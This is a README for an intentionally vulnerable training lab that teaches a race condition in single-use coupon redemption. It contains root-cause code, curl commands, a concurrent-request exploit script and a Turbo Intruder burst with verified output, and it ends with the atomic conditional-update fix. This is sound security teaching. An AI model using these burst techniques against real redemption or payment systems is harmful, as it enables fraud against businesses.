# Lab 10: Race Conditions (Single-Use Coupon Redemption Race)

- **Vulnerability Category**: Race Conditions (async promo-review queue + non-atomic single-use coupon redemption)
- **Difficulty**: Intermediate
- **Tech Stack**: Python 3.12 + Flask + Gunicorn (2 workers × 24 threads) + PostgreSQL 16 + async coupon-review worker
- **Roadmap Category**: 10 — Race Conditions
- **Docker Profile**: `race-02` (root `docker-compose.yml`, no separate lab compose file)
- **Product / Workspace**: Perkwise / Perkwise Rewards

---

## 📖 Scenario Overview

**Perkwise** is a calm, modern rewards wallet used by **Perkwise Rewards**.
Members apply promo codes to top up their wallet balance and can spend that
balance on a one-time **Founders' Circle** membership. Every promo redemption
is reviewed asynchronously by a background promo-review worker before the
wallet is credited.

You have valid credentials for a Perkwise member, **Jamie Park**:

```text
jamie.park@perkwise.test
shopper123
```

The rewards administrator is **Dana Whitfield**, Rewards Operations Lead:

```text
dana.whitfield@perkwise.test
```

Jamie starts with a `$0.00` wallet. The seeded promo code is **`WELCOME50`**:

| Field | Value |
|---|---|
| Code | `WELCOME50` (`Welcome bonus`) |
| Wallet credit | `$50.00` (`5000` cents) |
| Use cap | `max_uses = 1` (single-use) |
| Seeded `used_count` | `0` |
| Founders' Circle price | `$120.00` (`12000` cents) |

Jamie cannot open `/admin/audit` — it returns HTTP 403 — and `/membership`
shows no flag until a membership is actually purchased. However, Perkwise's
async redemption flow has a race condition:

1. `POST /api/coupons/redeem` inserts a `pending` `coupon_redemptions` row,
   sends `NOTIFY coupon_jobs`, and returns **HTTP 202**. The app does not reject
   based on `used_count`; eligibility is decided by the worker.
2. The worker claims queued jobs (`FOR UPDATE SKIP LOCKED`, up to 8 concurrently
   for `PROMO_WORKER_CONCURRENCY=8`) and starts each job's promo review.
3. Each job reads the coupon **without a lock** and checks
   `used_count < max_uses`. It then waits through an 800 ms simulated
   promo-review call while holding **no database lock**.
4. In vulnerable mode, finalize **unconditionally** increments `used_count`,
   credits the wallet by `amount_cents`, and marks the redemption `confirmed`.

Fire enough simultaneous `WELCOME50` redemptions and the first batch of jobs
all read the stale `used_count = 0` snapshot, wait out their review together,
and then all confirm. Each confirmation increments `used_count` and credits
`$50.00`. Multiple confirmations push Jamie's wallet past the `$120.00`
Founders' Circle price. Buy the membership and read the flag on `/membership`.

**Flag:** `FLAG{race_c0up0n_d0ub1e_sp3nd}`

> **No external promo service is contacted.** Perkwise is a synthetic lab; the
> 800 ms promo-review wait is an intentional simulated async external call so
> the race window is reliable and observable. The vulnerability is not the
> delay itself — it is the unlocked eligibility read followed by a non-atomic
> confirmation that never re-checks the single-use cap.

---

## 🧠 The Root Cause (Developer Mindset)

The vulnerable flow lives in `app/server.py` and `app/worker.py`.

### 1. The app accepts every redemption into the async queue

```python
# app/server.py — enqueue_redemption()
job = CouponRedemption(
    coupon_id=coupon.id,
    user_id=user.id,
    amount_cents=coupon.value_cents,
    status="pending",
    request_id=request_id,
)
db.add(job)
db.flush()
db.execute(
    text("SELECT pg_notify('coupon_jobs', :payload)"),
    {"payload": str(job.id)},
)
db.commit()
```

The enqueue endpoint checks only that the code exists and is active. It does
not reject because `used_count >= max_uses`; that decision is deferred to the
worker. This is normal for an async architecture — but it means any number of
pending rows can be created for the same single-use code.

### 2. Eligibility is read unlocked, then the job waits

```python
# app/worker.py — process_redemption()
with SessionLocal() as db:
    job = db.get(CouponRedemption, redemption_id)
    coupon = db.get(Coupon, job.coupon_id)
    user = db.get(User, job.user_id)
    eligible = bool(coupon.active and (coupon.used_count or 0) < coupon.max_uses)
    check = {
        "code": coupon.code,
        "used_count": coupon.used_count,
        "max_uses": coupon.max_uses,
        "email": user.email,
        "wallet_cents": user.wallet_cents,
    }
    # transaction ends here; no lock is held

time.sleep(config.PROMO_REVIEW_DELAY_MS / 1000.0)   # simulated review call
```

The transaction closes before the delay. Every job in the first concurrent
batch reads the same committed `used_count = 0` and every one computes
`eligible = True`.

### 3. Vulnerable finalize never re-checks the cap

```python
# app/worker.py — finalize_vulnerable()
new_used_count = db.scalar(
    update(Coupon)
    .where(Coupon.id == job.coupon_id)
    .values(used_count=Coupon.used_count + 1)
    .returning(Coupon.used_count)
)
new_wallet_cents = db.scalar(
    update(User)
    .where(User.id == job.user_id)
    .values(wallet_cents=User.wallet_cents + job.amount_cents)
    .returning(User.wallet_cents)
)
job.status = "confirmed"
job.reason = None
job.processed_at = utcnow()
db.commit()
```

The `used_count = used_count + 1` statement is atomic by itself, and the wallet
credit is atomic by itself, but neither statement enforces `max_uses`. The
worker trusts the stale `eligible` flag from Phase 1. With 24 simultaneous
redemptions and 8 concurrent slots, the first 8 jobs all finalize and confirm
(16 later jobs read `used_count = 8` and are correctly rejected as
`coupon_already_redeemed`). Result: `used_count = 8/1`, `confirmed = 8`,
wallet `$400.00`.

### 4. Membership purchase is correctly atomic

The membership purchase is **not** the bug — it is the payout target:

```python
# app/server.py — purchase_membership()
new_balance = db.scalar(
    update(User)
    .where(User.id == user_id, User.wallet_cents >= price)
    .values(wallet_cents=User.wallet_cents - price)
    .returning(User.wallet_cents)
)
```

If the wallet cannot cover `$120.00`, PostgreSQL updates zero rows, the handler
rolls back and returns **HTTP 402** with `shortfall_cents`. In secure mode,
`WELCOME50` credits exactly `$50.00`, so the `$120.00` purchase is declined with
a `$70.00` shortfall and `/membership` never shows the member flag.

---

## ⏱️ Race Timeline

```text
t0  Attacker: 24 × POST /api/coupons/redeem {"code":"WELCOME50"} (barrier-released)
t1  App:      each request INSERTs coupon_redemptions(status='pending'), pg_notify, COMMIT
              -> HTTP 202 with redemption id/request_id
t2  Worker:   claims up to 8 pending rows -> status='processing'
t3  Worker:   for each claimed job, unlocked SELECT coupon/user
              all 8 see used_count=0 < max_uses=1 -> eligible=True
              then each enters the 800 ms simulated promo-review wait (no lock held)
t4  App:      later requests keep queueing pending rows during the 800 ms window
t5  Worker:   first 8 finish review; vulnerable finalize unconditionally:
              UPDATE coupons SET used_count = used_count + 1
              UPDATE users SET wallet_cents = wallet_cents + 5000
              UPDATE coupon_redemptions SET status='confirmed'
              -> used_count=8, wallet=$400.00, confirmed=8
t6  Worker:   next claim batch reads used_count=8 -> 16 jobs rejected
              (coupon_already_redeemed)
t7  Attacker: opens /membership (no flag), POST /api/membership/purchase
              wallet $400.00 >= $120.00 -> HTTP 201, wallet $280.00, order ref
t8  Attacker: GET /membership -> member-only page contains FLAG{...}
```

In secure mode the same timeline reaches `t5`, but each job must first win a
conditional atomic update:

```sql
UPDATE coupons
SET used_count = used_count + 1
WHERE id = :coupon_id
  AND active IS TRUE
  AND used_count < max_uses
RETURNING used_count, max_uses;
```

PostgreSQL serializes concurrent updates on the coupon row and re-evaluates the
`WHERE` predicate after each waiting transaction acquires the lock. Exactly one
job sees `used_count = 0 < 1`, increments it to `1`, credits `$50.00`, and
confirms. The remaining jobs update zero rows, mark themselves rejected with
`reason = 'coupon_already_redeemed'`, and credit nothing.

---

## 📚 Real-World Background

This lab models the classic "single-use coupon / gift-card / promo-code
double-spend" race that appears whenever a limited-use resource is checked in
one transaction or at one moment and consumed later without an atomic guard:

- **Deferred eligibility checks**: the request path accepts work, and a worker
  checks eligibility before a slow external call (fraud review, promo service,
  payment gateway, email provider).
- **Time-of-check / time-of-use (TOCTOU)**: the worker reads `used_count` while
  unlocked, waits, and never verifies the value it read is still current.
- **Non-atomic consumption**: `used_count = used_count + 1` looks atomic, but
  without a guard predicate it does not enforce `used_count < max_uses`.
- **Async fan-out**: a pool of concurrent jobs multiplies one stale read into
  many confirmations, so the loss is not limited to a single double-spend.

Safe designs enforce the invariant at the moment of consumption, in the same
database statement that claims the resource:

```sql
UPDATE coupons
SET used_count = used_count + 1
WHERE id = :id AND active = TRUE AND used_count < max_uses;
```

If that update returns no row, the caller does not credit the wallet and does
not mark the redemption confirmed. Advisory locks, `SELECT ... FOR UPDATE` held
across the whole check-and-consume step, or a unique redemption ledger per
(coupon, user) can also serialize the decision, but the atomic conditional
update is the smallest and most robust fix.

Tools such as Burp Suite's **Turbo Intruder** and its last-byte
synchronization (`Engine.BURP2`) are commonly used to align race windows
against real applications. Here the 800 ms promo-review delay makes the window
naturally wide enough for ordinary concurrent HTTP workers, and the included
Turbo Intruder script reproduces the same burst from Burp.

---

## ⚡ Exploitation Walkthrough (Hacker Mindset)

### Step 1: Explore Perkwise

Start the lab from the repository root:

```bash
make up LAB=race-02
```

Open `http://127.0.0.1:8081` in a browser or use the API. The landing page
introduces Perkwise; sign in as Jamie from `/login` (demo credentials are shown
on the page) or with curl:

```bash
curl -i -c member.cookies \
  -X POST http://127.0.0.1:8081/api/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"jamie.park@perkwise.test","password":"shopper123"}'
```

Check the member surface:

- `GET /wallet` — Jamie's rewards wallet: `$0.00` balance, `WELCOME50` promo
  card, live redemption activity list, and wallet progress toward `$120.00`.
- `GET /membership` — Founders' Circle offer; shows **Not a member yet** and
  no flag.
- `GET /admin/audit` — returns **403** for Jamie (admin-only rewards audit).
- `GET /healthz` — mode, database status, worker readiness, coupon counters.
- `GET /api/wallet` — JSON snapshot used by the live wallet polling.

```bash
curl -i -b member.cookies http://127.0.0.1:8081/admin/audit
# HTTP/1.1 403 FORBIDDEN ... "Admin access required"
```

The welcome coupon is intentionally single-use:

```json
{
  "coupon": {
    "code": "WELCOME50",
    "value_cents": 5000,
    "max_uses": 1,
    "used_count": 0,
    "confirmed_count": 0,
    "invariant_broken": false
  },
  "wallet_cents": 0,
  "membership": null
}
```

### Step 2: Confirm the async redemption behavior

Queue one normal redemption:

```bash
curl -i -b member.cookies \
  -X POST http://127.0.0.1:8081/api/coupons/redeem \
  -H 'Content-Type: application/json' \
  -d '{"code":"WELCOME50"}'
```

The endpoint returns **HTTP 202** immediately with
`"message": "Promo code accepted for review. Your wallet will update shortly."`
and a redemption row id. Poll `/api/wallet`:

- `pending` → `processing` → `confirmed` (after the ~800 ms review).
- `used_count` becomes `1/1` and the wallet becomes `$50.00`.
- A second normal redemption is queued as `pending` too and only rejected by
  the worker with `coupon_already_redeemed`.

One normal redemption is not enough to reach the `$120.00` membership price.
The exploit is to queue a burst of simultaneous redemptions before the first
review batch finishes.

> If you already redeemed once, reset the lab before testing the exploit:
> `make reset LAB=race-02`. The verifier refuses to run on dirty state.

### Step 3: Run the automated exploit

```bash
python labs/10-race-conditions/race-02-coupon-redemption/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode vulnerable
```

The script performs:

1. `GET /healthz` — checks product `Perkwise`, mode, database, and the worker
   heartbeat (`worker_ready`).
2. Signs in as Jamie and verifies `/admin/audit` returns **403** with no flag.
3. Verifies fresh seeded state: wallet `$0.00`, `used_count=0/1`, no ledger
   rows, no membership (otherwise it tells you to run `make reset LAB=race-02`).
4. Releases 24 simultaneous `POST /api/coupons/redeem` requests for
   `WELCOME50` through a `threading.Barrier`, all using Jamie's session.
5. Polls `/api/wallet` until no redemption is `pending` or `processing`.
6. In vulnerable mode, requires at least 3 confirmations, consistent coupon
   counters (`used_count == confirmed_count == confirmed`), a broken
   single-use invariant, and a wallet equal to `confirmed × $50.00`.
7. Confirms `/membership` has no flag before purchase, buys Founders' Circle
   for `$120.00`, and reads the flag from `/membership` afterward.

Expected vulnerable output (verified):

```text
[*] Perkwise workspace='Perkwise Rewards' mode='vulnerable' database=True worker_ready=True
[+] Signed in as Perkwise member jamie.park@perkwise.test.
[+] Member session receives HTTP 403 on /admin/audit (flag hidden).
[*] Fresh state confirmed: wallet=$0.00, coupon=WELCOME50, used_count=0/1, membership=none
[*] Releasing 24 simultaneous WELCOME50 redemption requests through a shared barrier
[*] Burst finished: 24/24 requests queued (HTTP 202), max request time 1102.1 ms
[*] Settled ledger: confirmed=8 rejected=16 used_count=8/1 wallet=$400.00
[!] Race over-redeemed WELCOME50: 8 confirmations against max_uses=1, crediting $400.00.
[+] Coupon ledger shows used_count=8 and confirmed_count=8 (single-use invariant broken).
[+] Bought Founders' Circle for $120.00 (order PW-D147CAE8); wallet now $280.00.
[!] Member-only /membership page returned the flag: FLAG{race_c0up0n_d0ub1e_sp3nd}
[+] Test PASSED in vulnerable mode.
```

The exact number of confirmations depends on timing and
`PROMO_WORKER_CONCURRENCY`; with defaults the first 8-job batch confirms and the
remaining jobs are rejected. The order reference and timings vary per run.

Tuning options:

| Flag | Default | Purpose |
|---|---|---|
| `--url` | `http://127.0.0.1:8081` | Lab base URL |
| `--expected-mode` | none | Assert `vulnerable` or `secure` from `/healthz` |
| `--basic-auth` | none | Optional Basic Auth credentials as `user:password` |
| `--threads` | `24` | Simultaneous redemption requests released by the barrier |
| `--timeout` | `10` | Per-request HTTP timeout (seconds) |
| `--settle-timeout` | `15` | Seconds to wait for pending/processing jobs to settle |

### Step 4: Inspect the admin audit room

The member-facing wallet shows `used_count 8 / 1` and `8 confirmed` straight
from `/api/wallet` and `/wallet`. The admin-only audit page makes the broken
invariant explicit:

```bash
# Sign in as the seeded admin for the audit view
curl -i -c admin.cookies \
  -X POST http://127.0.0.1:8081/api/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"dana.whitfield@perkwise.test","password":"PerkwiseAdmin!2026"}'

curl -s -b admin.cookies http://127.0.0.1:8081/admin/audit | grep -E 'Single-use invariant broken|Invariant broken|8</strong>'
```

`/admin/audit` shows:

- A red **"Single-use invariant broken"** alert whenever `used_count` or the
  confirmed ledger count exceeds `max_uses`.
- The full redemption ledger (status, member, code, amount, request time, and
  outcome/reason) for every queued job.
- The promo worker heartbeat, process id, status, and processed-job count.
- The coupon snapshot (`WELCOME50`, active, `used_count` / `max_uses`).

With `MODE=vulnerable` after the race, Dana's audit shows **Invariant broken**,
`used_count 8 / 1`, and 24 ledger rows (8 confirmed, 16 rejected).

### Step 5: Verify a manual double-spend from the browser wiggle

Open two or more tabs (or a script) on `/wallet` as Jamie and submit
`WELCOME50` simultaneously. Each submission gets a "Promo code accepted for
review…" flash and the activity list fills with `pending` → `processing` →
`confirmed` rows. The live poller refreshes the wallet balance as the worker
confirms the first batch. Once the wallet exceeds `$120.00`, open
`/membership` and click **Join Founders' Circle — $120.00**. The page reloads
as a member and displays the flag with a copy button.

### Step 6: Solve the race with Burp Turbo Intruder

The lab includes a ready-to-use Turbo Intruder script:
`labs/10-race-conditions/race-02-coupon-redemption/turbo_intruder.py`.

1. Start the lab in vulnerable mode (fresh state) and proxy your browser
   through Burp.
2. Sign in to `http://127.0.0.1:8081` as Jamie and trigger one redemption from
   `/wallet` so the request appears in Burp HTTP history / Repeater:

   ```http
   POST /api/coupons/redeem HTTP/1.1
   Host: 127.0.0.1:8081
   Content-Type: application/json
   Cookie: session=...

   {"code":"WELCOME50"}
   ```

3. Right-click the request → **Extensions** → **Turbo Intruder** →
   **Send to Turbo Intruder**.
4. Replace the editor contents with `turbo_intruder.py` from this lab folder.
5. Click **Attack**.

How the script works:

- It queues `REQUESTS = 24` copies of the redemption request, using a shared
  gate (`welcome50-burst`) and `Engine.BURP2` single-packet timing when
  available, with 24 concurrent connections.
- Releasing all requests together keeps the pending queue full while the
  worker's first 8 jobs are inside the 800 ms review delay.
- In the results table, look for **HTTP 202** responses containing
  `"ok":true`; the script prints `WELCOME50 accepted into the promo queue
  (HTTP 202)` for each.
- Refresh `/wallet`, wait for the activity rows to settle to `confirmed`, then
  open `/membership`, buy Founders' Circle, and copy the flag.

If the wallet is still below `$120.00`, reset the lab (`make reset LAB=race-02`)
and re-run the attack with fresh state.

### Step 7: Verify secure mode blocks the race

Set `MODE=secure` in `.env`, reset the lab, and run the verifier against the
expected secure mode:

```bash
# Edit .env: MODE=secure
make reset LAB=race-02
python labs/10-race-conditions/race-02-coupon-redemption/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode secure
```

Expected secure output (verified):

```text
[*] Perkwise workspace='Perkwise Rewards' mode='secure' database=True worker_ready=True
[+] Signed in as Perkwise member jamie.park@perkwise.test.
[+] Member session receives HTTP 403 on /admin/audit (flag hidden).
[*] Fresh state confirmed: wallet=$0.00, coupon=WELCOME50, used_count=0/1, membership=none
[*] Releasing 24 simultaneous WELCOME50 redemption requests through a shared barrier
[*] Burst finished: 24/24 requests queued (HTTP 202), max request time 539.6 ms
[*] Settled ledger: confirmed=1 rejected=23 used_count=1/1 wallet=$50.00
[+] Exactly 1 of 24 simultaneous redemptions confirmed; 23 were rejected as coupon_already_redeemed.
[+] Wallet holds one credit: $50.00; coupon used_count=1/1.
[+] Membership purchase with the $50.00 wallet was declined with HTTP 402 (shortfall $70.00).
[+] Membership page keeps Jamie as a non-member with no flag in the HTML.
[+] Test PASSED in secure mode.
```

After restoring `MODE=vulnerable`, reset again before the next vulnerable run:

```bash
# Edit .env: MODE=vulnerable
make reset LAB=race-02
```

---

## 🪵 Full-Visibility Logging

This lab uses the shared JSON logging standard in `shared/python/lab_logging.py`
and the SQLAlchemy event logging hooks in `app/db.py`. Every service emits one
JSON object per line with full visibility for lab analysis:

- **HTTP** (`race02-app`): `http.request` and `http.response` include method,
  path, query/full path, remote address, headers, raw body, form/JSON data,
  Flask session data, request id, status, duration, response headers, and
  response body.
- **Business events** (`race02-app`, `race02-worker`): raw submitted credentials
  and password hashes on login, coupon enqueue/validation events, worker claims,
  unlocked eligibility snapshots (`used_count`, `max_uses`, `eligible`),
  promo-review start/finish, atomic claim results, confirmations/rejections
  with reasons, wallet credit amounts, membership purchase attempts/results,
  and page views (including flag presence on `/membership`).
- **SQLAlchemy** (`race02-app`, `race02-worker`): `db.connect`, `db.query`,
  `db.commit`, `db.rollback`, `db.disconnect` with full SQL, bound parameters,
  duration, and row counts. Set `LOG_SQL=0` to turn off query events.
- **PostgreSQL** (`race02-db`): `log_statement=all`, `log_connections=on`,
  `log_disconnections=on`, `log_duration=on`, and unrestricted parameter
  logging (`log_parameter_max_length=-1`,
  `log_parameter_max_length_on_error=-1`).

Useful event sequence for one vulnerable redemption (all jobs log; this is the
shape):

```json
{"event":"app.coupon_redemption_enqueued","redemption_id":1,"coupon_id":1,"user_id":1,"email":"jamie.park@perkwise.test","code":"WELCOME50","amount_cents":5000,"coupon_used_count":0,"coupon_max_uses":1,"notify_channel":"coupon_jobs","status":"pending"}
{"event":"app.coupon_redemption_enqueue_committed","redemption_id":1,"coupon_id":1,"user_id":1,"status":"pending"}
{"event":"worker.jobs_claimed","count":8,"redemption_ids":[1,2,3,4,5,6,7,8],"requested_limit":8,"status":"processing"}
{"event":"worker.eligibility_checked","redemption_id":1,"coupon_id":1,"user_id":1,"email":"jamie.park@perkwise.test","code":"WELCOME50","used_count":0,"max_uses":1,"active":true,"wallet_cents":0,"eligible":true,"reason":null,"mode":"vulnerable"}
{"event":"worker.promo_review_started","redemption_id":1,"code":"WELCOME50","delay_ms":800,"mode":"vulnerable"}
{"event":"worker.promo_review_finished","redemption_id":1,"code":"WELCOME50","delay_ms":800,"mode":"vulnerable"}
{"event":"worker.coupon_counter_incremented","redemption_id":1,"coupon_id":1,"used_count":1,"max_uses":1,"eligibility_snapshot_used_count":0,"invariant_enforced":false}
{"event":"worker.redemption_confirmed","redemption_id":1,"coupon_id":1,"user_id":1,"email":"jamie.park@perkwise.test","code":"WELCOME50","amount_cents":5000,"used_count":1,"max_uses":1,"wallet_cents":5000,"mode":"vulnerable"}
{"event":"worker.wallet_credited","redemption_id":1,"user_id":1,"email":"jamie.park@perkwise.test","amount_cents":5000,"wallet_cents":5000,"mode":"vulnerable"}
{"event":"worker.eligibility_checked","redemption_id":9,"used_count":8,"max_uses":1,"eligible":false,"reason":"coupon_already_redeemed"}
{"event":"worker.redemption_rejected","redemption_id":9,"reason":"coupon_already_redeemed","used_count":8,"max_uses":1}
```

In secure mode, the worker logs `worker.coupon_atomic_claim` with
`claimed: true` once and `claimed: false` for every loser, followed by
`worker.redemption_rejected` with `reason: "coupon_already_redeemed"`.

Useful inspection commands:

```bash
# App request/response and coupon events
make logs LAB=race-02

# Follow only the promo-review worker
docker compose --env-file .env --profile race-02 logs -f race02-worker

# Summarize confirmations, atomic claims, and rejections
docker compose --env-file .env --profile race-02 logs race02-worker \
  | grep -E 'worker.redemption_confirmed|worker.coupon_atomic_claim|worker.redemption_rejected'

# Raw SQL and parameters from PostgreSQL
docker compose --env-file .env --profile race-02 logs race02-db \
  | grep -E 'coupon_redemptions|used_count|wallet_cents'
```

Environment controls:

| Variable | Default | Effect |
|---|---|---|
| `MODE` | `vulnerable` | `vulnerable` enables the race; `secure` enforces atomic single-use |
| `LOG_LEVEL` | `INFO` | Python log level for the JSON logger |
| `LOG_SQL` | `1` | Set `0` to suppress SQLAlchemy `db.query` events |
| `LOG_BODY_LIMIT` | `65536` | Maximum response body bytes recorded per request |
| `RACE02_DB_NAME` | `perkwise` | PostgreSQL database name |
| `RACE02_DB_USER` | `perkwise` | PostgreSQL user |
| `RACE02_DB_PASSWORD` | `perkwise` | PostgreSQL password |
| `COUPON_VALUE_CENTS` | `5000` | `WELCOME50` wallet credit (`$50.00`) |
| `COUPON_MAX_USES` | `1` | Single-use cap on `WELCOME50` |
| `MEMBERSHIP_PRICE_CENTS` | `12000` | Founders' Circle price (`$120.00`) |
| `PROMO_REVIEW_DELAY_MS` | `800` | Simulated async promo-review delay (ms) |
| `PROMO_WORKER_CONCURRENCY` | `8` | Maximum concurrent redemption jobs in the worker |
| `PROMO_WORKER_POLL_SECONDS` | `0.2` | Worker fallback poll interval when no NOTIFY arrives (seconds) |
| `RACE02_WORKER_HEARTBEAT_SECONDS` | `0.5` | Worker heartbeat write interval (mapped to container `WORKER_HEARTBEAT_SECONDS`) |

> ⚠️ **Lab-only warning:** This logging intentionally records raw passwords,
> session cookies, headers, request bodies (including `WELCOME50` submissions),
> and SQL parameters without redaction. Never reuse this logging configuration
> for real credentials or production customer data.

---

## 🛡️ How to Fix (The Secure Solution)

Switch `.env` to `MODE=secure`, reset the lab volume, and rebuild:

```bash
# Edit .env: MODE=secure
make reset LAB=race-02
```

The secure implementation in `app/worker.py` keeps the same async queue,
800 ms review delay, and worker concurrency, but changes how the redemption is
finalized.

### 1. Claim one coupon use with an atomic conditional UPDATE

```python
# app/worker.py — finalize_secure()
claim_row = db.execute(
    update(Coupon)
    .where(
        Coupon.id == job.coupon_id,
        Coupon.active.is_(True),
        Coupon.used_count < Coupon.max_uses,
    )
    .values(used_count=Coupon.used_count + 1)
    .returning(Coupon.used_count, Coupon.max_uses)
).first()
```

PostgreSQL serializes concurrent updates to the same coupon row. Each waiting
transaction re-evaluates the `WHERE` predicate against the newly committed
`used_count`. Only one job can observe `used_count < max_uses` and increment
it; every other job's `UPDATE` matches zero rows and returns `None`.

### 2. Reject losers and never credit the wallet

```python
if claim_row is None:
    coupon = db.get(Coupon, job.coupon_id)
    job.status = "rejected"
    job.reason = "coupon_already_redeemed"
    job.processed_at = utcnow()
    db.commit()
    log("worker.coupon_atomic_claim", claimed=False, ...)
    log("worker.redemption_rejected", reason="coupon_already_redeemed", ...)
    return

new_used_count, max_uses = claim_row
# Only the single winner credits the wallet and confirms.
new_wallet_cents = db.scalar(
    update(User)
    .where(User.id == job.user_id)
    .values(wallet_cents=User.wallet_cents + job.amount_cents)
    .returning(User.wallet_cents)
)
job.status = "confirmed"
job.reason = None
job.processed_at = utcnow()
db.commit()
```

The coupon counter claim, wallet credit, and redemption confirmation commit in
one database transaction. A loser returns before touching the wallet.

### 3. Keep membership purchases atomic and balance-checked

The `$120.00` membership debit already uses a guarded atomic update:

```python
new_balance = db.scalar(
    update(User)
    .where(User.id == user_id, User.wallet_cents >= price)
    .values(wallet_cents=User.wallet_cents - price)
    .returning(User.wallet_cents)
)
```

Combined with the secure redemption fix, the wallet can hold at most `$50.00`
from `WELCOME50`, so any `$120.00` membership purchase fails with HTTP 402 and
`shortfall_cents: 7000`. `/membership` only shows the flag when a `memberships`
row exists, so the non-member page contains no flag.

### 4. What to verify after the fix

With `MODE=secure` and fresh state, run the exploit with
`--expected-mode secure` and confirm:

- 24 redemptions are queued and settled: **1 confirmed, 23 rejected**.
- Coupon state is `used_count = 1/1`, `confirmed_count = 1`,
  `invariant_broken = false`.
- Wallet balance is exactly `$50.00`.
- `POST /api/membership/purchase` returns **HTTP 402** with
  `shortfall_cents = 7000`; wallet and membership are unchanged.
- `GET /membership` contains **no** `FLAG{...}` and still shows the non-member
  offer.
- `/admin/audit` (as admin) shows **Invariant intact** and a worker heartbeat.

---

## 🧪 Lab Operations Cheat Sheet

All commands run from the repository root with `.env` present (copy
`.env.example` if needed).

```bash
# Start Race Lab 2 (vulnerable or secure per MODE in .env)
make up LAB=race-02

# Reset containers, PostgreSQL volume, seed data, and promo worker state
make reset LAB=race-02

# Stop the lab
make down LAB=race-02

# Follow logs
make logs LAB=race-02

# Automated exploit test against the configured mode
make test LAB=race-02

# Explicit mode assertion
python labs/10-race-conditions/race-02-coupon-redemption/exploit.py \
  --url http://127.0.0.1:8081 --expected-mode vulnerable
```

| Service | Role | Published host port |
|---|---|---|
| `race02-app` | Flask + Gunicorn web app, coupon enqueue, membership purchase | `${HOST_BIND_IP}:${PORT}` → `5000` |
| `race02-db` | PostgreSQL 16 with full statement logging and seeded schema | none |
| `race02-worker` | Async promo-review worker (LISTEN/NOTIFY + polling, 8 threads) | none |

- Seeded accounts: Jamie Park (`jamie.park@perkwise.test` / `shopper123`,
  member), Dana Whitfield (`dana.whitfield@perkwise.test` /
  `PerkwiseAdmin!2026`, admin — lab facilitator account for `/admin/audit`).
- Seeded data: `WELCOME50` (`$50.00`, `max_uses=1`, `used_count=0`), Jamie
  wallet `$0.00`, no memberships, empty `coupon_redemptions` ledger.
- The worker resets any stale `processing` rows back to `pending` on startup and
  writes its heartbeat to `worker_state` every `WORKER_HEARTBEAT_SECONDS`.
- `/healthz` reports `worker_ready: true` only when the heartbeat is fresh
  within 5 seconds; the exploit waits for it before starting a burst.
